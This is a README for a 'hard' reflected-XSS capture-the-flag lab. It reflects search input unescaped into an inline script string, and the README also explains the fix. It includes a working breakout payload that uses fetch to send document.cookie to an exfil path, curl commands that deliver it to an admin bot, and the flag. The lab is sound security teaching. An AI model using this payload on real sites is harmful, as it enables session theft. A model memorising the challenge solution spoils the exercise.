# Reflected XSS — Hard

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Hard — HTML context is genuinely fixed; the bug moved to a different context

## Real-World Context

Extremely common real pattern: a team fixes XSS in the visible page content,
then ships an unrelated feature (analytics, a "last searched" widget, a
debug banner) that reflects the *same* user input into an inline
`<script>` block, assuming the earlier HTML-escaping fix already covers
it. HTML-escaping and JS-string-escaping are different transformations —
fixing one context does nothing for the other.

## Objective

Your medium-tier SVG payload no longer works — check the page source,
the visible search-results `<div>` really is HTML-escaped now. But the
page also ships a small inline analytics snippet that logs your search
term as a raw JS string. Break out of it.

Flag: `FLAG{reflected_xss_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11003
```

Visit: `http://localhost:11003`

## Tools to Use

- **Burp Suite** (Repeater) — view the raw response source for `/search`
  to see exactly where your input lands outside the escaped `<div>`
- **curl** — submit the working payload and poll the solve

## Hints

1. Confirm the medium-tier bypass is dead: `<svg onload=...>` now renders
   as inert, visible text (HTML-entity-encoded), not a live element.
2. View the full page source of a search result, not just the results
   `<div>`. Is your input used anywhere else on the page?
3. There's an inline `<script>` block near the bottom that interpolates
   your search term directly as a JS string literal — with no escaping
   for that context at all.
4. You need to close the JS string early, add your own statement, and
   neutralize whatever comes after on that line (a JS line comment
   handles the rest cleanly).

## Curl Hints

```bash
# Confirm HTML-escaping genuinely holds now:
curl -s "http://localhost:11003/search?q=<script>alert(1)</script>" \
  | grep -o 'You searched for:[^<]*'

# The script block looks like:  var lastQuery = "<your input>";
# Breakout payload: close the string, add a statement, comment out the rest.
# %2B is the url-encoded "+" needed for the JS concatenation to survive
# as a literal plus once it reaches the server.
PAYLOAD="http://localhost:11003/search?q=\";fetch(\"/exfil?stolen=\"%2Bdocument.cookie);//"

curl -s -X POST http://localhost:11003/report-to-admin \
  --data-urlencode "url=$PAYLOAD"

sleep 2
curl -s http://localhost:11003/check-solve
```

## What's Actually Happening (read after solving)

```js
const safeForHtml = escapeHtml(raw);          // ✅ fixes the HTML context
// ...
var lastQuery = "${raw}";                      // 🚨 same raw value, JS-string context, unescaped
```

The payload `";fetch("/exfil?stolen="+document.cookie);//` turns the
line into:

```js
var lastQuery = "";fetch("/exfil?stolen="+document.cookie);//";
```

The empty string closes `lastQuery` harmlessly, your `fetch()` call
executes as a real statement, and `//` comments out the leftover `";`
that would otherwise be a syntax error. The real fix: encode for every
context a value is written into, separately — HTML-entity-encode for
HTML body/attribute content, JSON-stringify (and never allow a literal
`</script>` substring) for anything placed inside an inline `<script>`
block, or better, don't interpolate user input into inline scripts at
all — pass it via a `data-*` attribute on an HTML-escaped element and
read it from JS instead.
